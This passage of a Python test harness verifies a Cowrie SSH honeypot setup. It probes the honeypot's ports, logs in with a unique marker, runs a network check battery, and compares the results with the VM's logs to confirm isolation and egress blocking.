    user = args.user or input("honeypot SSH user (from data/cowrie/etc/userdb.txt): ").strip()
    password = getpass.getpass("honeypot SSH password: ")
    marker = f"CDP-KALI-{uuid.uuid4().hex[:12]}"
    probes, transcript = [], {}
    for host, port, expect, cid in ((args.host, args.port, {"open"}, "K.ssh_port"),
                                    (args.host, CONTROL_PORT, {"refused", "timeout"}, "K.control_port_host"),
                                    (EXTENSION_ADDR, CONTROL_PORT, {"timeout", "error:101", "error:113", "refused"},
                                     "K.control_port_direct")):
        r = tcp_probe(host, port)
        probes.append({"id": cid, "check": f"Kali -> {host}:{port} is {'/'.join(sorted(expect))} (got {r})",
                       "pass": r in expect})
    s = SshSession(user, password, args.host, args.port)
    try:
        transcript["marker"] = s.run(f"echo {marker}")
        for cmd in NET_BATTERY:
            transcript[cmd] = s.run(cmd + "; echo rc=$?")
    finally:
        s.close()
    keyed = {cmd: transcript.get(cmd, "") for cmd in NET_BATTERY}
    probes += [{"id": cid, "check": desc, "pass": ok} for cid, desc, ok in kali_session_checks(keyed)]
    result = {"test": "T09-v2 kali", "run_at": now_iso(), "host": socket.gethostname(), "markers": [marker],
              "probes": probes, "transcript": transcript, "pass": all(p["pass"] for p in probes)}
    Path(args.out).expanduser().write_text(json.dumps(result, indent=2) + "\n")
    for p in probes:
        print(f"[{'PASS' if p['pass'] else 'FAIL'}] {p['id']} {p['check']}")
    n = sum(p["pass"] for p in probes)
    print(f"{'PASS' if result['pass'] else 'FAIL'} {n} / {len(probes)} -> {args.out}")
    return 0 if result["pass"] else 1


def cmd_import_kali(args) -> int:
    kali = json.loads(Path(args.file).read_text())
    events_by_marker = {}
    for marker in kali.get("markers", []):
        try:
            events_by_marker[marker] = log_events(find_session_id(marker, timeout=5.0))
        except TimeoutError:
            events_by_marker[marker] = []
    chk = evaluate_import(kali, events_by_marker)
    return save("kali", [chk], {"kali_run_at": kali.get("run_at"), "markers": kali.get("markers")})


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = ap.add_subparsers(dest="cmd", required=True)
    va = sub.add_parser("vm-actions", help="per-profile before/after checks from the VM")
    va.add_argument("--profiles", nargs="*", choices=PROFILES, help="limit to these profiles (default: all eight)")
    sub.add_parser("isolation", help="two concurrent sessions, only one changes")
    eg = sub.add_parser("egress", help="compare two captures of the DOCKER-USER counters")
    eg.add_argument("before")
    eg.add_argument("after")
    k = sub.add_parser("kali", help="the attacker path, run on Kali")
    k.add_argument("--out", required=True)
    k.add_argument("--user")
    k.add_argument("--host", default=SSH_HOST)
    k.add_argument("--port", type=int, default=SSH_PORT)
    ik = sub.add_parser("import-kali", help="match a Kali result with Cowrie's JSONL on the VM")
    ik.add_argument("file")
    args = ap.parse_args(argv)
    return {"vm-actions": cmd_vm_actions, "isolation": cmd_isolation, "egress": cmd_egress, "kali": cmd_kali,
            "import-kali": cmd_import_kali}[args.cmd](args)


if __name__ == "__main__":
    raise SystemExit(main())
